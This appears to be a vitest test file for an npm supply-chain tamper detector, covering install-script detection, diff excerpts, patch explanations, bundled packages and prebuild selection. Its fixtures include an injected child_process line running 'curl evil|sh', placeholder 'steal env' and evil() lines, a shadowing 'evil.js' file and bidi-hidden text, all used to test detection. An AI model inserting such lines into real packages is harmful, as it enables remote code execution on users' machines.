import { describe, expect, it } from 'vitest';
import {
  ancestorIds,
  binTargets,
  cachePoisonNotes,
  changedLines,
  clipLine,
  defineExaminer,
  explainByPatch,
  finding,
  fitSummary,
  hostPrebuild,
  isBareFile,
  isCodeLike,
  isInertFile,
  isManifestFile,
  isProbablyText,
  jsonChanges,
  jsonEqual,
  jsonPreview,
  lineCount,
  lineDiffExcerpt,
  looksExecutable,
  looksNative,
  npmBinShebangFix,
  printable,
  publishedInstallScripts,
  publishedShape,
  resolutionShadow,
  rootGypFiles,
  runsNodeGypBuild,
  summaryOf,
  tooLargeToDiff,
  trueBodyOf,
} from '../../src/crew/shared.js';
import type { PrebuildHost } from '../../src/crew/shared.js';
import type { Patient } from '../../src/types.js';
import { makeBody, makeContext, makeInstalled, makeLedgerEntry, makePatch, smallPackage } from '../helpers/bodies.js';

describe('publishedInstallScripts', () => {
  const files = (...names: string[]): Set<string> => new Set(names);

  it('returns the explicit preinstall/install/postinstall scripts only', () => {
    expect(publishedInstallScripts({ scripts: { postinstall: 'node x.js', test: 'vitest', prepare: 'tsc' } }, files('x.js'))).toEqual({ postinstall: 'node x.js' });
  });
  it('adds the implicit node-gyp rebuild for a root *.gyp file, as npm does', () => {
    expect(publishedInstallScripts({}, files('binding.gyp', 'src/a.cc'))).toEqual({ install: 'node-gyp rebuild' });
    expect(publishedInstallScripts({}, files('addon.gyp'))).toEqual({ install: 'node-gyp rebuild' });
    expect(publishedInstallScripts({ scripts: { postinstall: 'p' } }, files('binding.gyp'))).toEqual({ postinstall: 'p', install: 'node-gyp rebuild' });
  });
  it('omits the implicit script when install/preinstall exist, gypfile is false, or the gyp file is not at the root', () => {
    expect(publishedInstallScripts({ scripts: { install: 'make' } }, files('binding.gyp'))).toEqual({ install: 'make' });
    expect(publishedInstallScripts({ scripts: { preinstall: 'pre' } }, files('binding.gyp'))).toEqual({ preinstall: 'pre' });
    expect(publishedInstallScripts({ gypfile: false }, files('binding.gyp'))).toEqual({});
    expect(publishedInstallScripts({}, files('deps/binding.gyp', '.hidden.gyp'))).toEqual({});
  });
  it('ignores empty and non-string scripts (npm skips them) and odd scripts fields', () => {
    expect(publishedInstallScripts({ scripts: { install: '', postinstall: 42 as unknown as string } }, files('binding.gyp'))).toEqual({ install: 'node-gyp rebuild' });
    expect(publishedInstallScripts({ scripts: ['postinstall'] as unknown as Record<string, string> }, files())).toEqual({});
  });
  it('accepts a Map of files too', () => {
    expect(rootGypFiles(new Map([['binding.gyp', 1], ['a.js', 2]]))).toEqual(['binding.gyp']);
  });
});

describe('file kinds', () => {
  it('isCodeLike recognises scripts, native code and build files but not data or type declarations', () => {
    for (const f of ['index.js', 'lib/a.cjs', 'x.mjs', 'a.ts', 'b.tsx', 'build/Release/addon.node', 'w.wasm', 'install.sh', 'run.cmd', 'binding.gyp', 'lib/libfoo.so.1.2', 'A.JS']) {
      expect(isCodeLike(f), f).toBe(true);
    }
    for (const f of ['README.md', 'package.json', 'index.d.ts', 'x.d.mts', 'a.js.map', 'LICENSE', '.npmignore', 'gyp/pylib/__pycache__/a.pyc', 'data.txt']) {
      expect(isCodeLike(f), f).toBe(false);
    }
  });
  it('looksExecutable sniffs hashbangs and native binaries', () => {
    expect(looksExecutable(Buffer.from('#!/bin/sh\necho hi\n'))).toBe(true);
    expect(looksExecutable(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1]))).toBe(true);
    expect(looksExecutable(Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 7, 0]))).toBe(true);
    expect(looksExecutable(Buffer.from([0x00, 0x61, 0x73, 0x6d, 1, 0]))).toBe(true);
    expect(looksExecutable(Buffer.from('MZ\x90\x00'))).toBe(true);
    expect(looksExecutable(Buffer.from('hello world'))).toBe(false);
    expect(looksExecutable(Buffer.from('#'))).toBe(false);
    expect(looksExecutable(undefined)).toBe(false);
  });
  it('isProbablyText looks for NUL in the first 8 KiB only', () => {
    expect(isProbablyText(Buffer.from('plain'))).toBe(true);
    expect(isProbablyText(Buffer.from([0x41, 0x00, 0x42]))).toBe(false);
    expect(isProbablyText(Buffer.concat([Buffer.alloc(8192, 0x41), Buffer.from([0])]))).toBe(true);
  });
});

describe('lineDiffExcerpt', () => {
  const original = "'use strict';\nmodule.exports = 1;\n";

  it('shows an appended line as the money shot (+1 −0)', () => {
    expect(lineDiffExcerpt(original, `${original}// MALICIOUS: steal env\n`)).toEqual({ added: 1, removed: 0, excerpt: '+ // MALICIOUS: steal env' });
  });
  it('ignores a missing final newline when lines are appended', () => {
    expect(lineDiffExcerpt('a\nb', 'a\nb\nevil()\n')).toEqual({ added: 1, removed: 0, excerpt: '+ evil()' });
  });
  it('shows replacements as - then +', () => {
    expect(lineDiffExcerpt('a\nb\nc\n', 'a\nB\nc\n')).toEqual({ added: 1, removed: 1, excerpt: '- b\n+ B' });
  });
  it('strips CR from CRLF lines in the excerpt', () => {
    expect(lineDiffExcerpt('a\r\n', 'a\r\nb\r\n').excerpt).toBe('+ b');
  });
  it('caps the excerpt at maxLines, ending with a count of the rest', () => {
    const after = Array.from({ length: 30 }, (_, i) => `line ${i}`).join('\n');
    const { added, excerpt } = lineDiffExcerpt('', after, 12);
    const lines = excerpt.split('\n');
    expect(added).toBe(30);
    expect(lines).toHaveLength(12);
    expect(lines[11]).toBe('… 19 more changed lines');
  });
  it('clips long minified lines around the change, each line at most 160 characters', () => {
    const prefix = 'a'.repeat(5000);
    const before = `${prefix};module.exports=1;\n`;
    const after = `${prefix};require("child_process").exec("curl evil|sh");module.exports=1;\n`;
    const { excerpt } = lineDiffExcerpt(before, after);
    const [minus, plus] = excerpt.split('\n');
    expect(minus?.length).toBeLessThanOrEqual(160);
    expect(plus?.length).toBeLessThanOrEqual(160);
    expect(plus).toContain('child_process');
    expect(plus?.startsWith('+ …')).toBe(true);
  });
  it('escapes terminal control and bidi characters in quoted code', () => {
    const { excerpt } = lineDiffExcerpt('', 'x = 1; \u001b[2K‮// hidden\n');
    expect(excerpt).toBe('+ x = 1; \\u001b[2K\\u202e// hidden');
  });
  it('falls back to a deterministic multiset diff for huge rewrites', () => {
    const before = Array.from({ length: 6000 }, (_, i) => `old ${i}`).join('\n');
    const after = Array.from({ length: 6000 }, (_, i) => `new ${i}`).join('\n');
    const a = lineDiffExcerpt(before, after);
    expect(a.added).toBe(6000);
    expect(a.removed).toBe(6000);
    expect(lineDiffExcerpt(before, after)).toEqual(a);
  });
  it('changedLines numbers added lines in the new text', () => {
    expect(changedLines('a\nb\n', 'a\nX\nb\nY\n').filter((l) => l.op === '+').map((l) => [l.lineNo, l.text])).toEqual([
      [2, 'X'],
      [4, 'Y'],
    ]);
  });
  it('clipLine keeps short lines and windows long ones', () => {
    expect(clipLine('short')).toBe('short');
    const clipped = clipLine('x'.repeat(100) + 'NEEDLE' + 'y'.repeat(300), 100, 60);
    expect(clipped).toHaveLength(60);
    expect(clipped).toContain('NEEDLE');
  });
});

describe('npm explanations', () => {
  it("npmBinShebangFix mirrors bin-links: only the hashbang line's CRLF becomes LF", () => {
    const crlf = Buffer.from('#!/usr/bin/env node\r\nconsole.log(1)\r\n');
    expect(npmBinShebangFix(crlf)?.toString()).toBe('#!/usr/bin/env node\nconsole.log(1)\r\n');
    expect(npmBinShebangFix(Buffer.from('#!/usr/bin/env node\nx\r\n'))).toBeUndefined();
    expect(npmBinShebangFix(Buffer.from('console.log(1)\r\n'))).toBeUndefined();
  });
  it('binTargets normalises paths like npm and honours directories.bin', () => {
    expect([...binTargets({ name: 'x', bin: './bin/cli.js' }, [])]).toEqual(['bin/cli.js']);
    expect([...binTargets({ bin: { a: 'bin/a', b: '../../escape.js', c: 3 as unknown as string } }, [])].sort()).toEqual(['bin/a', 'escape.js']);
    expect([...binTargets({ directories: { bin: './scripts' } }, ['scripts/a', 'scripts/sub/b', 'lib/c'])].sort()).toEqual(['scripts/a', 'scripts/sub/b']);
    expect(binTargets({ bin: { a: 'x' }, directories: { bin: 'scripts' } }, ['scripts/a']).has('scripts/a')).toBe(false);
  });
});

describe('explainByPatch', () => {
  const before = 'module.exports = 1;\n';
  const after = 'module.exports = 2;\n';

  it('accepts a patch that produces exactly the disk bytes', () => {
    const patch = makePatch('index.js', before, after);
    expect(explainByPatch(Buffer.from(before), Buffer.from(after), [patch])).toEqual([patch]);
  });
  it('rejects a patch when the disk holds anything more', () => {
    const patch = makePatch('index.js', before, after);
    expect(explainByPatch(Buffer.from(before), Buffer.from(`${after}evil()\n`), [patch])).toBeUndefined();
  });
  it('applies several patches cumulatively in file order', () => {
    const p1 = makePatch('index.js', before, after, { patchFile: '/project/patches/pkg+1.0.0+001.patch' });
    const p2 = makePatch('index.js', after, 'module.exports = 3;\n', { patchFile: '/project/patches/pkg+1.0.0+002.patch' });
    expect(explainByPatch(Buffer.from(before), Buffer.from('module.exports = 3;\n'), [p2, p1])).toEqual([p1, p2]);
  });
  it('explains created files only with creating patches', () => {
    const create = makePatch('new.js', '', 'added();\n', { creates: true });
    expect(explainByPatch(undefined, Buffer.from('added();\n'), [create])).toEqual([create]);
    expect(explainByPatch(undefined, Buffer.from('added();\n'), [makePatch('new.js', '', 'added();\n')])).toBeUndefined();
  });
  it('treats a patch that cannot apply as no explanation', () => {
    const patch = makePatch('index.js', 'something else\n', after);
    expect(explainByPatch(Buffer.from(before), Buffer.from(after), [patch])).toBeUndefined();
    expect(explainByPatch(Buffer.from(before), Buffer.from(after), [])).toBeUndefined();
  });
});

describe('trueBodyOf', () => {
  const parentTree = {
    ...smallPackage({ name: 'parent', bundleDependencies: ['child'] }),
    'node_modules/child/package.json': '{"name":"child","version":"2.0.0"}\n',
    'node_modules/child/index.js': 'bundled();\n',
    'node_modules/child/node_modules/grand/index.js': 'grand();\n',
  };
  const parentBody = makeBody(parentTree, { name: 'parent', version: '1.0.0' });

  it('derives a dependency-bundled body from the bundling package tarball', async () => {
    const patient: Patient = {
      id: 'node_modules/parent/node_modules/child',
      name: 'child',
      version: '2.0.0',
      ledger: makeLedgerEntry({ name: 'child', version: '2.0.0', path: 'node_modules/parent/node_modules/child', inBundle: true, integrity: undefined, resolved: undefined }),
      installed: makeInstalled({}),
    };
    const registryCopy = makeBody({ 'index.js': 'different();\n' }, { name: 'child', version: '2.0.0' });
    const ctx = makeContext({ patient, body: registryCopy, bodies: { 'node_modules/parent': parentBody } });
    const { body, bundledIn } = await trueBodyOf(ctx);
    expect(bundledIn).toBe('node_modules/parent');
    expect([...(body?.files.keys() ?? [])].sort()).toEqual(['index.js', 'node_modules/grand/index.js', 'package.json']);
    expect(body?.read('index.js')?.toString()).toBe('bundled();\n');
    expect(body?.manifest).toEqual({ name: 'child', version: '2.0.0' });
    expect(body?.integrity).toBe(parentBody.integrity);
  });
  it('reports why when no ancestor body carries the bundled files', async () => {
    const patient: Patient = {
      id: 'node_modules/parent/node_modules/child',
      name: 'child',
      version: '2.0.0',
      ledger: makeLedgerEntry({ name: 'child', version: '2.0.0', inBundle: true, integrity: undefined }),
    };
    const ctx = makeContext({ patient, bodyOfThrows: ['node_modules/parent'] });
    expect(await trueBodyOf(ctx)).toEqual({ missing: 'bundled inside a parent package whose true body is unavailable' });
  });
  it('uses ctx.body for packages bundled by the project root (they keep their own integrity)', async () => {
    const body = makeBody(smallPackage());
    const patient: Patient = { id: 'node_modules/pkg', name: 'pkg', version: '1.0.0', ledger: makeLedgerEntry({ name: 'pkg', version: '1.0.0', inBundle: true }) };
    expect((await trueBodyOf(makeContext({ patient, body }))).body).toBe(body);
  });
  it('ancestorIds lists enclosing packages outermost first', () => {
    expect(ancestorIds('node_modules/a/node_modules/@s/b/node_modules/c')).toEqual(['node_modules/a', 'node_modules/a/node_modules/@s/b']);
    expect(ancestorIds('node_modules/a')).toEqual([]);
  });
});

describe('summaries, text and the examiner wrapper', () => {
  it('fitSummary keeps one line of at most 60 characters with no trailing period', () => {
    expect(fitSummary('all good.')).toBe('all good');
    const long = fitSummary('x'.repeat(100));
    expect(long).toHaveLength(60);
    expect(long.endsWith('…')).toBe(true);
    expect(fitSummary('a\n b')).toBe('a b');
    expect(fitSummary('wait...')).toBe('wait');
    expect(fitSummary('...')).toBe('');
  });

  it('fitSummary stays linear on 300 KB of dots (DG-SEC-09)', () => {
    for (const input of ['.'.repeat(300_000) + 'x', 'x' + '.'.repeat(300_000), ' .'.repeat(150_000)]) {
      const started = performance.now();
      fitSummary(input);
      expect(performance.now() - started).toBeLessThan(50);
    }
  });
  it('summaryOf shortens a long path before cutting the message', () => {
    const f = finding('byte-diff', 'FILE_MODIFIED', 'very/deep/directory/structure/inside/the/package/index.js altered after publication (+1 −0)', {
      file: 'very/deep/directory/structure/inside/the/package/index.js',
    });
    expect(summaryOf(f)).toBe('…/index.js altered after publication (+1 −0)');
  });
  it('printable escapes ANSI and bidi controls but keeps tabs', () => {
    expect(printable('a\u001b[31mb\tc⁦')).toBe('a\\u001b[31mb\tc\\u2066');
  });
  it('finding takes severity from the catalogue unless downgraded', () => {
    expect(finding('byte-diff', 'FILE_MODIFIED', 'm').severity).toBe('critical');
    expect(finding('script-sniffer', 'INSTALL_SCRIPT_ADDED', 'm', { severity: 'warn' }).severity).toBe('warn');
    expect(finding('graph-drift', 'STRAY_PACKAGE', 'm', { detail: '' })).not.toHaveProperty('detail');
  });
  it('cachePoisonNotes picks out failed cache verification notes', () => {
    expect(
      cachePoisonNotes([
        'npm cache entry failed integrity; the tarball was re-downloaded and verified',
        'served from registry',
        'possible cache poisoning',
        'The npm cache does not hold a verified tarball for x (an npm cache entry for it exists but failed verification)',
        'not in the npm cache, and the download failed: ECONNRESET',
      ]),
    ).toEqual([
      'npm cache entry failed integrity; the tarball was re-downloaded and verified',
      'possible cache poisoning',
      'The npm cache does not hold a verified tarball for x (an npm cache entry for it exists but failed verification)',
    ]);
  });
  it('defineExaminer turns a throw into ORGAN_ERROR and an abstain', async () => {
    const broken = defineExaminer('provenance', 'Provenance', async () => {
      throw new Error('kaboom');
    });
    const report = await broken.examine(makeContext({ patient: { id: 'node_modules/x', name: 'x', version: '1.0.0' } }));
    expect(report.vote).toBe('abstain');
    expect(report.summary).toBe('examiner failed: kaboom');
    expect(report.findings).toMatchObject([{ organ: 'provenance', code: 'ORGAN_ERROR', severity: 'warn', message: 'Provenance failed and abstains: kaboom' }]);
  });
  it('defineExaminer sorts findings and votes with voteFrom', async () => {
    const organ = defineExaminer('graph-drift', 'Graph-drift', async () => ({
      examined: true,
      summary: 'two findings.',
      findings: [finding('graph-drift', 'NON_REGISTRY_SOURCE', 'b'), finding('graph-drift', 'IDENTITY_SWAP', 'a')],
    }));
    const report = await organ.examine(makeContext({ patient: { id: 'node_modules/x', name: 'x', version: '1.0.0' } }));
    expect(report.vote).toBe('monster');
    expect(report.summary).toBe('two findings');
    expect(report.findings.map((f) => f.code)).toEqual(['IDENTITY_SWAP', 'NON_REGISTRY_SOURCE']);
  });
});

describe('what Node could load (field test: added-file hijacks)', () => {
  it('only an allowlist of inert kinds is data; extension-less names never are', () => {
    for (const f of ['README.md', 'docs/a.markdown', 'notes.txt', 'a.js.map', 'index.d.ts', 'x.d.mts', 'y.d.cts', 'logo.png', 'i.svg', 'data.json', 'npm-debug.log', 'README.ko', 'LICENSE-MIT.txt', '.DS_Store', '.eslintcache']) {
      expect(isInertFile(f), f).toBe(true);
    }
    for (const f of ['LICENSE', 'LICENSE-MIT', 'src/common', 'index.js', 'a.node', 'x.cjs', 'run.sh', 'x.unknownext', 'readme.js']) {
      expect(isInertFile(f), f).toBe(false);
    }
    expect(isBareFile('src/common')).toBe(true);
    expect(isBareFile('.gitignore')).toBe(false);
    expect(isManifestFile('lib/package.json')).toBe(true);
    expect(isManifestFile('lib/package.json.bak')).toBe(false);
  });

  it('resolutionShadow names how Node would reach an added file in place of published code', () => {
    const shape = publishedShape(new Map<string, unknown>([['src/common.js', 1], ['full/index.js', 1], ['lib/index.js', 1], ['index.js', 1]]));
    expect(resolutionShadow('src/common', shape)).toBe("require('./src/common') loads it before the published src/common.js");
    expect(resolutionShadow('full.js', shape)).toBe("require('./full') loads it before the published folder full/");
    expect(resolutionShadow('lib/index.json', shape)).toBe("it answers require('./lib/index') next to the published lib/index.js");
    expect(resolutionShadow('index.js/evil.js', shape)).toBe('it sits in index.js/, a folder that replaced the published file index.js');
    expect(resolutionShadow('lib/node_modules/x/index.js', shape)).toMatch(/^it sits in lib\/node_modules\//);
    expect(resolutionShadow('lib/other.json', shape)).toBeUndefined();
    expect(resolutionShadow('build/Release/a.node', shape)).toBeUndefined();
  });

  it('looksNative accepts ELF, Mach-O, PE and wasm, never a hashbang script', () => {
    expect(looksNative(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1]))).toBe(true);
    expect(looksNative(Buffer.from('MZ\x90\x00'))).toBe(true);
    expect(looksNative(Buffer.from([0x00, 0x61, 0x73, 0x6d, 1, 0]))).toBe(true);
    expect(looksNative(Buffer.from('#!/usr/bin/env node\n'))).toBe(false);
    expect(looksExecutable(Buffer.from('#!/usr/bin/env node\n'))).toBe(true);
    expect(looksNative(Buffer.from('module.exports = 1'))).toBe(false);
    expect(looksNative(undefined)).toBe(false);
  });
});

describe('node-gyp-build prebuild selection (field test 44: bcrypt)', () => {
  const host: PrebuildHost = { platform: 'linux', arch: 'x64', abi: '127', uv: '1', armv: '', libc: 'glibc' };
  const files = (...names: string[]): string[] => names;

  it('runsNodeGypBuild recognises the command, also behind env setup, but not look-alikes', () => {
    expect(runsNodeGypBuild({ install: 'node-gyp-build' })).toBe(true);
    expect(runsNodeGypBuild({ install: 'cross-env ZERO_AR_DATE=1 node-gyp-build' })).toBe(true);
    expect(runsNodeGypBuild({ install: 'node-gyp-build "node build.js"' })).toBe(true);
    expect(runsNodeGypBuild({ install: 'node-gyp rebuild' })).toBe(false);
    expect(runsNodeGypBuild({ install: 'node-gyp-build-optional-packages' })).toBe(false);
    expect(runsNodeGypBuild({ install: 'prebuild-install || node-gyp rebuild' })).toBe(false);
  });

  it('picks a prebuild the way node-gyp-build 4.x does', () => {
    expect(hostPrebuild(files('prebuilds/linux-x64/bcrypt.glibc.node', 'prebuilds/linux-x64/bcrypt.musl.node'), '', host)).toBe('prebuilds/linux-x64/bcrypt.glibc.node');
    expect(hostPrebuild(files('prebuilds/linux-x64/bcrypt.musl.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('prebuilds/linux-x64/node.napi.node'), '', host)).toBe('prebuilds/linux-x64/node.napi.node');
    expect(hostPrebuild(files('prebuilds/linux-x64/node.abi115.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('prebuilds/linux-x64/node.abi127.node'), '', host)).toBe('prebuilds/linux-x64/node.abi127.node');
    expect(hostPrebuild(files('prebuilds/linux-x64/electron.abi127.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('prebuilds/darwin-x64+arm64/x.node', 'prebuilds/win32-x64/x.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('prebuilds/linux-arm64+x64/x.node'), '', host)).toBe('prebuilds/linux-arm64+x64/x.node');
    // single-arch folders win, and node-gyp-build looks in that one only
    expect(hostPrebuild(files('prebuilds/linux-arm64+x64/x.node', 'prebuilds/linux-x64/x.musl.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('prebuilds/linux-x64/README.md', 'prebuilds/linux-x64/deep/x.node'), '', host)).toBeUndefined();
    expect(hostPrebuild(files('lib/binding/prebuilds/linux-x64/x.node'), 'lib/binding/', host)).toBe('lib/binding/prebuilds/linux-x64/x.node');
    expect(hostPrebuild(files('prebuilds/linux-x64/x.node'), '', { ...host, libc: 'musl' })).toBe('prebuilds/linux-x64/x.node');
  });
});

describe('bounded evidence (field tests 30, 31)', () => {
  it('tooLargeToDiff stops line diffs above 1 MiB or 20 000 lines', () => {
    expect(tooLargeToDiff(Buffer.from('a\n'))).toBeUndefined();
    expect(tooLargeToDiff(Buffer.alloc(1024 * 1024 + 1, 0x61))).toBe(`file too large (${1024 * 1024 + 1} bytes)`);
    expect(tooLargeToDiff(Buffer.from('a\n'.repeat(20_001)))).toBe('file too large (20001 lines)');
    expect(lineCount(Buffer.from('a\nb'))).toBe(2);
    expect(lineCount(Buffer.from(''))).toBe(0);
  });

  it('jsonEqual and jsonChanges survive a 10 000-deep value without recursion', () => {
    const deep = `${'['.repeat(10_000)}${']'.repeat(10_000)}`;
    expect(jsonEqual(JSON.parse(deep), JSON.parse(deep))).toBe(true);
    const changes = jsonChanges('{"name":"x"}', `{"name":"x","x":${deep}}`);
    expect(changes?.summary).toBe('1 key added');
    expect(changes?.excerpt.startsWith('+ x: [[[[')).toBe(true);
    expect((changes?.excerpt.length ?? 0) <= 200).toBe(true);
    const deepObject = JSON.parse(`${'{"a":'.repeat(5_000)}1${'}'.repeat(5_000)}`) as unknown;
    expect(jsonChanges('{"a":1}', JSON.stringify({ b: 1 }))?.count).toBe(2);
    expect(jsonPreview(deepObject).length).toBeLessThanOrEqual(160);
  });

  it('jsonEqual gives up (undefined) beyond its budget instead of running away', () => {
    const wide = Array.from({ length: 100 }, (_, i) => i);
    expect(jsonEqual(wide, [...wide], 10)).toBeUndefined();
  });
});
